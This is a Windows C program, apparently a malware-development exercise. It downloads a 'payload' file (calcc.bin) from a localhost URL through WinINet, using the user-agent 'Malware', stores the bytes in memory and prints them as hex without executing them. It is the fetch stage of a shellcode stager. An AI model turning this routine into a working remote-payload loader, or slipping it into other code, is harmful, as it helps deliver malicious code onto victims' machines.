#include <Windows.h>
#include <stdio.h>
#include <wininet.h>

#pragma comment (lib, "Wininet.lib")
#define PAYLOAD L"http://127.0.0.1/calcc.bin"

BOOL GetPayloadFromUrl(LPCWSTR szUrl, PBYTE* pPayloadBytes, SIZE_T* sPayloadSize) 
{


	BOOL bSTATE = TRUE;
	HINTERNET hInternet = NULL;
	HINTERNET hInternetFile = NULL;
	DWORD dwBytesRead = NULL;
	SIZE_T sSize = NULL;
	PBYTE pBytes = NULL;
	PBYTE pTmpBytes = NULL;

	hInternet = InternetOpenW(L"Malware", NULL, NULL, NULL, NULL);
	if (hInternet == NULL) {
		printf("[!] InternetOpenW Failed With Error : %d \n", GetLastError());
		bSTATE = FALSE; goto _EndOfFunction;
	}

	hInternetFile = InternetOpenUrlW(hInternet, szUrl, NULL, NULL, INTERNET_FLAG_HYPERLINK | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID, NULL);
	if (hInternetFile == NULL) {
		printf("[!] InternetOpenUrlW Failed With Error : %d \n", GetLastError());
		bSTATE = FALSE; goto _EndOfFunction;

	}

	pTmpBytes = (PBYTE)(LocalAlloc(LPTR, 1024));
	if (pTmpBytes == NULL) {
		bSTATE = FALSE; goto _EndOfFunction;
	}

	while (TRUE)
	{

		if (!InternetReadFile(hInternetFile, pTmpBytes, 1024, &dwBytesRead)) {
			printf("[!} InternetReadFile Failed With Error : %d \n", GetLastError());
			bSTATE = FALSE; goto _EndOfFunction;


		}

		sSize += dwBytesRead;

		if (pBytes == NULL) 
		{
			pBytes = (PBYTE)LocalAlloc(LPTR, dwBytesRead);
		}
		else
		{
			pBytes = (PBYTE)LocalReAlloc(pBytes, sSize, LMEM_MOVEABLE | LMEM_ZEROINIT);
		}

		if (pBytes == NULL) {
			bSTATE = FALSE; goto _EndOfFunction;
		}
		
	

		memcpy((PVOID)(pBytes + (sSize - dwBytesRead)), pTmpBytes, dwBytesRead);
		memset(pTmpBytes, '\0', dwBytesRead);

		if (dwBytesRead < 1024) 
		break;
		



		
	}


	*pPayloadBytes = pBytes;
	*sPayloadSize = sSize;


_EndOfFunction:
	if (hInternet)
		InternetCloseHandle(hInternet);											// Closing handle 
	if (hInternetFile)
		InternetCloseHandle(hInternetFile);										// Closing handle
	if (hInternet)
		InternetSetOptionW(NULL, INTERNET_OPTION_SETTINGS_CHANGED, NULL, 0);	// Closing Wininet connection
	if (pTmpBytes)
		LocalFree(pTmpBytes);

	return bSTATE;

	
}

int main() {

	

	SIZE_T Size = NULL;
	PBYTE Bytes = NULL;

	if (!GetPayloadFromUrl(PAYLOAD, &Bytes, &Size)) {
		return - 1;

	}

	printf("[#] Address Payload : 0x%p \n", Bytes);
	printf("[#] Address Memory size: %ld \n", Size);

	for (int i = 0; i < Size; i++) {
		if (i % 16 == 0)
			printf("\n\t");
		printf("%0.2X", Bytes[i]);
	}
	printf("\n\n");

	LocalFree(Bytes);
	printf("[#} Press <Enter to Quit ...");
	getchar();
	return 0;

}
